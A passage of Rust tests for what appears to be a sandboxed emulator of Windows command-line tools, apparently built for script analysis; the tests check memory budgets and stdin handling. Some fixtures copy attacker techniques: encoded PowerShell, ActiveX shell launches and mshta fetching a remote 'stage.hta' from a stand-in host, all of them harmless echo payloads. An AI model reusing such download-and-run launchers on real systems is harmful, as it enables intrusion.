    let utf16 = command
        .encode_utf16()
        .flat_map(u16::to_le_bytes)
        .collect::<Vec<_>>();
    let encoded = base64::engine::general_purpose::STANDARD.encode(&utf16);
    let required = base64::decoded_len_estimate(encoded.len()) + command.len();
    for scheduled in [false, true] {
        for enough in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_accounted_memory_bytes: Some(required - usize::from(!enough)),
                ..AnalysisLimits::default()
            });
            let intent = ProcessIntent {
                program: "pwsh".into(),
                args: vec!["-EncodedCommand".into(), encoded.clone()],
                command_line: "pwsh encoded memory test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"input".to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .map(|slice| slice.unwrap().result.unwrap())
                    .map_err(|error| {
                        matches!(
                            error,
                            RunboxError::Host(emulator_core::HostError::MemoryLimit)
                        )
                    })
            } else {
                runbox
                    .process_request(intent)
                    .map(|result| result.unwrap())
                    .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
            };
            if enough {
                assert_eq!(result.unwrap().stdout, b"ok\n");
            } else {
                assert!(matches!(result, Err(true)));
            }
            assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn powershell_encoded_command_preserves_lossy_text_decoding() {
    let mut utf16 = "Write-Output '".encode_utf16().collect::<Vec<_>>();
    utf16.push(0xd800);
    utf16.extend("'".encode_utf16());
    let utf16 = utf16
        .into_iter()
        .flat_map(u16::to_le_bytes)
        .collect::<Vec<_>>();
    for bytes in [utf16.as_slice(), b"Write-Output '\xff'".as_slice()] {
        let encoded = base64::engine::general_purpose::STANDARD.encode(bytes);
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        let result = runbox
            .process_request(ProcessIntent {
                program: "pwsh".into(),
                args: vec!["-EncodedCommand".into(), encoded],
                command_line: "pwsh encoded text test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: Vec::new(),
                current_directory: "/".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.stdout, "\u{fffd}\n".as_bytes());
    }
}

#[test]
fn makecab_input_and_output_share_memory_budget() {
    let total = 4 + b"CFX-CAB\0".len() + 4 + "first".len() + 4;
    for (scheduled, enough, existing) in [
        (false, false, false),
        (true, false, true),
        (false, true, false),
        (true, true, false),
    ] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(total - usize::from(!enough)),
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file(r"C:\first", b"data")
            .unwrap();
        if existing {
            runbox
                .host_mut()
                .add_virtual_file(r"C:\out.cab", b"old")
                .unwrap();
        }
        let intent = ProcessIntent {
            program: "makecab.exe".into(),
            args: vec![r"C:\first".into(), r"C:\out.cab".into()],
            command_line: "makecab memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .map(|record| record.and_then(|record| record.result))
                .map_err(|error| {
                    matches!(
                        error,
                        RunboxError::Host(emulator_core::HostError::MemoryLimit)
                    )
                })
        } else {
            runbox
                .process_request(intent)
                .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
        };
        if enough {
            assert_eq!(result.unwrap().unwrap().exit_code, 0);
            assert_eq!(
                runbox.host().virtual_file(r"C:\out.cab"),
                Some(b"CFX-CAB\0\x05\0\0\0firstdata".as_slice())
            );
        } else {
            assert!(matches!(result, Err(true)));
            assert!(runbox.host().snapshot().limits_reached > 0);
            assert_eq!(
                runbox.host().virtual_file(r"C:\out.cab"),
                existing.then_some(b"old".as_slice())
            );
        }
        assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
    }
}

#[test]
fn archive_utilities_propagate_source_read_memory_errors() {
    for (program, args) in [
        ("makecab.exe", vec![r"C:\input"]),
        ("expand.exe", vec![r"C:\input"]),
        ("extrac32.exe", vec![r"C:\input"]),
        ("tar.exe", vec!["-xf", r"C:\input"]),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new(AnalysisLimits {
                max_accounted_memory_bytes: Some(3),
                ..AnalysisLimits::default()
            });
            runbox
                .host_mut()
                .add_virtual_file(r"C:\input", b"data")
                .unwrap();
            let intent = ProcessIntent {
                program: program.into(),
                args: args.iter().map(|arg| (*arg).into()).collect(),
                command_line: "archive source memory test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: Vec::new(),
                current_directory: r"C:\".into(),
                causes: Vec::new(),
            };
            if scheduled {
                runbox.process_intent(intent.clone()).unwrap();
                assert!(
                    matches!(
                        runbox.run_next_process_slice(),
                        Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
                    ),
                    "{program}"
                );
            } else {
                assert!(
                    matches!(
                        runbox.process_request(intent.clone()),
                        Err(emulator_core::HostError::MemoryLimit)
                    ),
                    "{program}"
                );
            }
            let mut missing = Runbox::new(AnalysisLimits::default());
            let result = missing.process_request(intent).unwrap().unwrap();
            assert_ne!(result.exit_code, 0, "{program}");
        }
    }
}

#[test]
fn tar_creation_staging_respects_memory_budget() {
    for (size, output_len, high_water, scheduled, enough) in [
        (1, 2_048, 2_048, false, false),
        (1, 2_048, 2_048, true, true),
        (2_000, 3_584, 4_560, false, false),
        (2_000, 3_584, 4_560, true, true),
    ] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(high_water - usize::from(!enough)),
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file(r"C:\first", &vec![b'a'; size])
            .unwrap();
        let intent = ProcessIntent {
            program: "tar.exe".into(),
            args: ["-cf", r"C:\out.tar", r"C:\first"]
                .into_iter()
                .map(str::to_owned)
                .collect(),
            command_line: "tar staging memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .map(|record| record.and_then(|record| record.result))
                .map_err(|error| {
                    matches!(
                        error,
                        RunboxError::Host(emulator_core::HostError::MemoryLimit)
                    )
                })
        } else {
            runbox
                .process_request(intent)
                .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
        };
        if enough {
            assert_eq!(result.unwrap().unwrap().exit_code, 0);
            assert_eq!(
                runbox.host().virtual_file(r"C:\out.tar").unwrap().len(),
                output_len
            );
        } else {
            assert!(matches!(result, Err(true)));
            assert!(runbox.host().snapshot().limits_reached > 0);
            assert!(runbox.host().virtual_file(r"C:\out.tar").is_none());
        }
        assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
    }
}

#[test]
fn tar_creation_propagates_source_read_memory_errors_without_partial_output() {
    for (scheduled, existing) in [(false, false), (true, false), (false, true), (true, true)] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(5_120),
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file(r"C:\first", b"a")
            .unwrap();
        runbox
            .host_mut()
            .add_virtual_file(r"C:\second", &vec![b'a'; 6_000])
            .unwrap();
        if existing {
            runbox
                .host_mut()
                .add_virtual_file(r"C:\out.tar", b"existing")
                .unwrap();
        }
        let intent = ProcessIntent {
            program: "tar.exe".into(),
            args: ["-cf", r"C:\out.tar", r"C:\first", r"C:\second"]
                .into_iter()
                .map(str::to_owned)
                .collect(),
            command_line: "tar source memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        if scheduled {
            runbox.process_intent(intent).unwrap();
            assert!(matches!(
                runbox.run_next_process_slice(),
                Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
            ));
        } else {
            assert!(matches!(
                runbox.process_request(intent),
                Err(emulator_core::HostError::MemoryLimit)
            ));
        }
        assert_eq!(
            runbox.host().virtual_file(r"C:\out.tar"),
            existing.then_some(b"existing".as_slice())
        );
        assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
    }
}

#[test]
fn windows_script_host_file_memory_errors_propagate() {
    for (program, path) in [
        ("wscript.exe", r"C:\test.js"),
        ("mshta.exe", r"C:\test.hta"),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new(AnalysisLimits {
                max_accounted_memory_bytes: Some(
                    3 + if program == "mshta.exe" {
                        path.len()
                    } else {
                        0
                    },
                ),
                ..AnalysisLimits::default()
            });
            runbox
                .host_mut()
                .add_virtual_file(path, b"WScript.Echo('ok');")
                .unwrap();
            let intent = ProcessIntent {
                program: program.into(),
                args: vec![path.into()],
                command_line: "script host memory test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: Vec::new(),
                current_directory: r"C:\".into(),
                causes: Vec::new(),
            };
            if scheduled {
                runbox.process_intent(intent).unwrap();
                assert!(
                    matches!(
                        runbox.run_next_process_slice(),
                        Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
                    ),
                    "{program}"
                );
            } else {
                assert!(
                    matches!(
                        runbox.process_request(intent),
                        Err(emulator_core::HostError::MemoryLimit)
                    ),
                    "{program}"
                );
            }
        }
    }
}

#[test]
fn windows_script_host_text_shares_child_memory_budget() {
    let script = br#"var shell = new ActiveXObject("WScript.Shell"); shell.Run("cmd.exe /c echo ok", 0, true);"#;
    for (program, path) in [
        ("wscript.exe", r"C:\test.js"),
        ("mshta.exe", r"C:\test.hta"),
    ] {
        for scheduled in [false, true] {
            for enough in [false, true] {
                let mut runbox = Runbox::new(AnalysisLimits {
                    max_accounted_memory_bytes: Some(
                        script.len()
                            + "echo ok".len()
                            + if program == "mshta.exe" {
                                path.len()
                            } else {
                                0
                            }
                            - usize::from(!enough),
                    ),
                    ..AnalysisLimits::default()
                });
                runbox.host_mut().add_virtual_file(path, script).unwrap();
                let intent = ProcessIntent {
                    program: program.into(),
                    args: vec![path.into()],
                    command_line: "script host child memory test".into(),
                    origin: "test".into(),
                    depth: 0,
                    stdin: Vec::new(),
                    current_directory: r"C:\".into(),
                    causes: Vec::new(),
                };
                let result = if scheduled {
                    runbox.process_intent(intent).unwrap();
                    runbox
                        .run_next_process_slice()
                        .map(|slice| slice.unwrap().result.unwrap())
                        .map_err(|error| {
                            matches!(
                                error,
                                RunboxError::Host(emulator_core::HostError::MemoryLimit)
                            )
                        })
                } else {
                    runbox
                        .process_request(intent)
                        .map(|result| result.unwrap())
                        .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
                };
                if enough {
                    assert_eq!(result.unwrap().exit_code, 0, "{program}");
                } else {
                    assert!(matches!(result, Err(true)), "{program}");
                }
                assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
            }
        }
    }
}

#[test]
fn associated_windows_script_text_shares_child_memory_budget() {
    let script = br#"var shell = new ActiveXObject("WScript.Shell"); shell.Run("cmd.exe /c echo ok", 0, true);"#;
    for scheduled in [false, true] {
        for enough in [false, true] {
            let mut runbox = Runbox::new(AnalysisLimits {
                max_accounted_memory_bytes: Some(
                    script.len() + "echo ok".len() - usize::from(!enough),
                ),
                ..AnalysisLimits::default()
            });
            runbox
                .host_mut()
                .add_virtual_file(r"C:\test.js", script)
                .unwrap();
            let intent = ProcessIntent {
                program: r"C:\test.js".into(),
                args: Vec::new(),
                command_line: "associated Windows Script memory test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: Vec::new(),
                current_directory: r"C:\".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .map(|slice| slice.unwrap().result.unwrap())
                    .map_err(|error| {
                        matches!(
                            error,
                            RunboxError::Host(emulator_core::HostError::MemoryLimit)
                        )
                    })
            } else {
                runbox
                    .process_request(intent)
                    .map(|result| result.unwrap())
                    .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
            };
            if enough {
                assert_eq!(result.unwrap().exit_code, 0);
            } else {
                assert!(matches!(result, Err(true)));
            }
            assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn associated_vbscript_text_shares_child_memory_budget() {
    let script = b"Set shell = CreateObject(\"WScript.Shell\")\nresult = shell.Run(\"cmd.exe /c echo ok\", 0, True)\n";
    for (scheduled, enough) in [(false, false), (false, true), (true, false), (true, true)] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(script.len() + "echo ok".len() - usize::from(!enough)),
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file(r"C:\test.vbs", script)
            .unwrap();
        let intent = ProcessIntent {
            program: r"C:\test.vbs".into(),
            args: Vec::new(),
            command_line: "associated VBScript memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .map(|slice| slice.unwrap().result.unwrap())
                .map_err(|error| {
                    matches!(
                        error,
                        RunboxError::Host(emulator_core::HostError::MemoryLimit)
                    )
                })
        } else {
            runbox
                .process_request(intent)
                .map(|result| result.unwrap())
                .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
        };
        if enough {
            assert_eq!(result.unwrap().exit_code, 0);
        } else {
            assert!(matches!(result, Err(true)));
        }
        assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
    }
}

#[test]
fn mshta_inline_text_shares_child_memory_budget() {
    let target =
        r#"javascript:new ActiveXObject("WScript.Shell").Run("cmd.exe /c echo ok", 0, true)"#;
    for (scheduled, enough) in [(false, false), (false, true), (true, false), (true, true)] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(target.len() + "echo ok".len() - usize::from(!enough)),
            ..AnalysisLimits::default()
        });
        let intent = ProcessIntent {
            program: "mshta.exe".into(),
            args: vec![target.into()],
            command_line: "mshta inline memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .map(|slice| slice.unwrap().result.unwrap())
                .map_err(|error| {
                    matches!(
                        error,
                        RunboxError::Host(emulator_core::HostError::MemoryLimit)
                    )
                })
        } else {
            runbox
                .process_request(intent)
                .map(|result| result.unwrap())
                .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
        };
        if enough {
            assert_eq!(result.unwrap().exit_code, 0);
        } else {
            assert!(matches!(result, Err(true)));
        }
        assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
    }
}

#[test]
fn mshta_remote_text_shares_child_memory_budget() {
    let url = "https://example.invalid/stage.hta";
    let script = r#"var shell = new ActiveXObject("WScript.Shell"); shell.Run("cmd.exe /c echo ok", 0, true);"#;
    for (scheduled, enough) in [(false, false), (false, true), (true, false), (true, true)] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(
                url.len() + script.len() + "echo ok".len() - usize::from(!enough),
            ),
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .register_network_response("GET", url, NetworkResponse::text(script));
        let intent = ProcessIntent {
            program: "mshta.exe".into(),
            args: vec![url.into()],
            command_line: "mshta remote memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .map(|slice| slice.unwrap().result.unwrap())
                .map_err(|error| {
                    matches!(
                        error,
                        RunboxError::Host(emulator_core::HostError::MemoryLimit)
                    )
                })
        } else {
            runbox
                .process_request(intent)
                .map(|result| result.unwrap())
                .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
        };
        if enough {
            assert_eq!(result.unwrap().exit_code, 0);
        } else {
            assert!(matches!(result, Err(true)));
        }
        assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
    }
}

#[test]
fn powershell_command_and_stdin_share_memory_budget() {
    let command = "Write-Output 'ok'";
    let input = b"input";
    for scheduled in [false, true] {
        for enough in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_accounted_memory_bytes: Some(
                    command.len() + input.len() - usize::from(!enough),
                ),
                ..AnalysisLimits::default()
            });
            let intent = ProcessIntent {
                program: "pwsh".into(),
                args: vec!["-Command".into(), "Write-Output".into(), "'ok'".into()],
                command_line: "pwsh command memory test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: input.to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .map(|slice| slice.unwrap().result.unwrap())
                    .map_err(|error| {
                        matches!(
                            error,
                            RunboxError::Host(emulator_core::HostError::MemoryLimit)
                        )
                    })
            } else {
                runbox
                    .process_request(intent)
                    .map(|result| result.unwrap())
                    .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
            };
            if enough {
                assert_eq!(result.unwrap().stdout, b"ok\n");
            } else {
                assert!(matches!(result, Err(true)));
            }
            assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn powershell_implicit_command_and_stdin_share_memory_budget() {
    let command = "Write-Output 'ok'";
    let input = b"input";
    for scheduled in [false, true] {
        for enough in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_accounted_memory_bytes: Some(
                    command.len() + input.len() - usize::from(!enough),
                ),
                ..AnalysisLimits::default()
            });
            let intent = ProcessIntent {
                program: "pwsh".into(),
                args: vec!["-NoProfile".into(), "Write-Output".into(), "'ok'".into()],
                command_line: "pwsh implicit command memory test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: input.to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .map(|slice| slice.unwrap().result.unwrap())
                    .map_err(|error| {
                        matches!(
                            error,
                            RunboxError::Host(emulator_core::HostError::MemoryLimit)
                        )
                    })
            } else {
                runbox
                    .process_request(intent)
                    .map(|result| result.unwrap())
                    .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
            };
            if enough {
                assert_eq!(result.unwrap().stdout, b"ok\n");
            } else {
                assert!(matches!(result, Err(true)));
            }
            assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn powershell_file_and_stdin_share_memory_budget() {
    let script = b"Write-Output ok\n";
    let input = b"input";
    for scheduled in [false, true] {
        for enough in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_accounted_memory_bytes: Some(script.len() + input.len() - usize::from(!enough)),
                ..AnalysisLimits::default()
            });
            runbox
                .host_mut()
                .add_virtual_file("/test.ps1", script)
                .unwrap();
            let intent = ProcessIntent {
                program: "pwsh".into(),
                args: vec!["-File".into(), "/test.ps1".into()],
                command_line: "pwsh file memory test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: input.to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .map(|slice| slice.unwrap().result.unwrap())
                    .map_err(|error| {
                        matches!(
                            error,
                            RunboxError::Host(emulator_core::HostError::MemoryLimit)
                        )
                    })
            } else {
                runbox
                    .process_request(intent)
                    .map(|result| result.unwrap())
                    .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
            };
            if enough {
                assert_eq!(result.unwrap().stdout, b"ok\n");
            } else {
                assert!(matches!(result, Err(true)));
            }
            assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn powershell_child_reports_unconsumed_stdin() {
    for (args, expected_code) in [
        (vec!["-Command", "Write-Output ok"], 0),
        (vec!["-File", "/tmp/missing.ps1"], 1),
        (vec!["-EncodedCommand", "invalid!"], 1),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_trace_events: 0,
                ..AnalysisLimits::default()
            });
            let intent = ProcessIntent {
                program: "pwsh".into(),
                args: args.iter().map(|arg| (*arg).into()).collect(),
                command_line: "pwsh stdin-test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"first\nsecond\n".to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .unwrap()
                    .unwrap()
                    .result
                    .unwrap()
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(result.exit_code, expected_code, "{args:?}, {scheduled}");
            assert_eq!(result.stdin_consumed, Some(0), "{args:?}, {scheduled}");
        }
    }
    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file(r"C:\Temp\script.ps1", b"Write-Output ok")
        .unwrap();
    let result = runbox
        .process_request(ProcessIntent {
            program: r"C:\Temp\script.ps1".into(),
            args: Vec::new(),
            command_line: r"C:\Temp\script.ps1".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"retained".to_vec(),
            current_directory: r"C:\Temp".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"ok\n");
    assert_eq!(result.stdin_consumed, Some(0));

    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "pwsh -Command 'Write-Output ok'; cat".into()],
            command_line: "bash -c powershell-stdin-test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"retained\n".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"ok\nretained\n");
}

#[test]
fn cmd_child_reports_unconsumed_stdin() {
    for (command, scheduled) in [
        ("echo ok", false),
        ("echo ok", true),
        ("", false),
        ("", true),
    ] {
        let mut runbox = Runbox::new_linux(AnalysisLimits {
            max_trace_events: 0,
            ..AnalysisLimits::default()
        });
        let intent = ProcessIntent {
            program: "cmd.exe".into(),
            args: vec!["/c".into(), command.into()],
            command_line: "cmd.exe stdin-test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"retained\n".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .unwrap()
                .unwrap()
                .result
                .unwrap()
        } else {
            runbox.process_request(intent).unwrap().unwrap()
        };
        assert_eq!(result.stdin_consumed, Some(0), "{command:?}, {scheduled}");
    }

    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file(r"C:\Temp\script.bat", b"@echo ok")
        .unwrap();
    for path in [r"C:\Temp\script.bat", r"C:\Temp\missing.cmd"] {
        let result = runbox
            .process_request(ProcessIntent {
                program: path.into(),
                args: Vec::new(),
                command_line: path.into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"retained".to_vec(),
                current_directory: r"C:\Temp".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.stdin_consumed, Some(0), "{path}");
    }

    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "cmd.exe /c echo ok; cat".into()],
            command_line: "bash -c cmd-stdin-test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"retained\n".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"ok\r\nretained\n");
}

#[test]
fn windows_text_utilities_report_stdin_consumption() {
    for (program, args, expected) in [
        ("find.exe", vec![], 0),
        ("find.exe", vec!["needle"], 12),
        ("findstr.exe", vec!["needle"], 12),
        ("more.com", vec![], 12),
        ("sort.exe", vec![], 12),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits::default());
            let intent = ProcessIntent {
                program: program.into(),
                args: args.iter().map(|arg| (*arg).into()).collect(),
                command_line: program.into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"needle\nmore\n".to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .unwrap()
                    .unwrap()
                    .result
                    .unwrap()
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(result.stdin_consumed, Some(expected), "{program}: {args:?}");
        }
    }

    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "find.exe; cat".into()],
            command_line: "bash -c find-stdin-test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"retained\n".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"retained\n");
}

#[test]
fn windows_text_utilities_with_file_operands_leave_stdin_unread() {
    for (program, args, expected) in [
        (
            "find.exe",
            vec!["needle", "data.txt"],
            b"needle file\n".as_slice(),
        ),
        (
            "findstr.exe",
            vec!["needle", "data.txt"],
            b"needle file\n".as_slice(),
        ),
        ("more.com", vec!["data.txt"], b"needle file\n".as_slice()),
        ("sort.exe", vec!["data.txt"], b"needle file\n".as_slice()),
        ("find.exe", vec!["needle", "missing.txt"], b"".as_slice()),
    ] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        runbox
            .host_mut()
            .add_virtual_file("/data.txt", b"needle file\n")
            .unwrap();
        let result = runbox
            .process_request(ProcessIntent {
                program: program.into(),
                args: args.iter().map(|arg| (*arg).into()).collect(),
                command_line: program.into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"needle stdin\n".to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.stdin_consumed, Some(0), "{program}: {args:?}");
        assert_eq!(result.stdout, expected, "{program}: {args:?}");
    }

    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file(r"C:\Temp\data.txt", b"needle file\r\n")
        .unwrap();
    let result = runbox
        .process_request(ProcessIntent {
            program: "findstr.exe".into(),
            args: vec!["needle".into(), "data.txt".into()],
            command_line: "findstr needle data.txt".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"ignored\n".to_vec(),
            current_directory: r"C:\Temp".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"needle file\n");
    assert_eq!(result.stdin_consumed, Some(0));

    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/data.txt", b"needle file\n")
        .unwrap();
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "find.exe needle data.txt; cat".into()],
            command_line: "bash -c find-file-test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"retained\n".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"needle file\nretained\n");
}

#[test]
fn windows_text_utilities_report_missing_file_errors() {
    for (program, args, expected) in [
        (
            "find.exe",
            vec!["needle", "data.txt", "missing.txt"],
            b"needle\n".as_slice(),
        ),
        (
            "findstr.exe",
            vec!["needle", "data.txt", "missing.txt"],
            b"needle\n".as_slice(),
        ),
        (
            "more.com",
            vec!["data.txt", "missing.txt"],
            b"needle\n".as_slice(),
        ),
        (
            "sort.exe",
            vec!["data.txt", "missing.txt"],
            b"needle\n".as_slice(),
        ),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits::default());
            runbox
                .host_mut()
                .add_virtual_file("/data.txt", b"needle\n")
                .unwrap();
            let intent = ProcessIntent {
                program: program.into(),
                args: args.iter().map(|arg| (*arg).into()).collect(),
                command_line: program.into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"retained\n".to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .unwrap()
                    .unwrap()
                    .result
                    .unwrap()
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_ne!(result.exit_code, 0, "{program}, scheduled {scheduled}");
            assert!(
                !result.stderr.is_empty(),
                "{program}, scheduled {scheduled}"
            );
            assert_eq!(result.stdout, expected, "{program}, scheduled {scheduled}");
            assert_eq!(
                result.stdin_consumed,
                Some(0),
                "{program}, scheduled {scheduled}"
            );
        }
    }
}

#[test]
fn child_stream_handle_memory_limit_propagates() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_accounted_memory_bytes: Some(256),
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(
            r"C:\reader.js",
            br#"var f = new ActiveXObject("Scripting.FileSystemObject"); var input = f.OpenTextFile("C:\\data.txt", 1); WScript.Echo(input.ReadLine());"#,
        )
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\data.txt", &vec![b'x'; 1024])
        .unwrap();
    let result = runbox.process_request(ProcessIntent {
        program: "wscript.exe".into(),
        args: vec![r"C:\reader.js".into()],
        command_line: r"wscript.exe C:\reader.js".into(),
        origin: "test".into(),
        depth: 0,
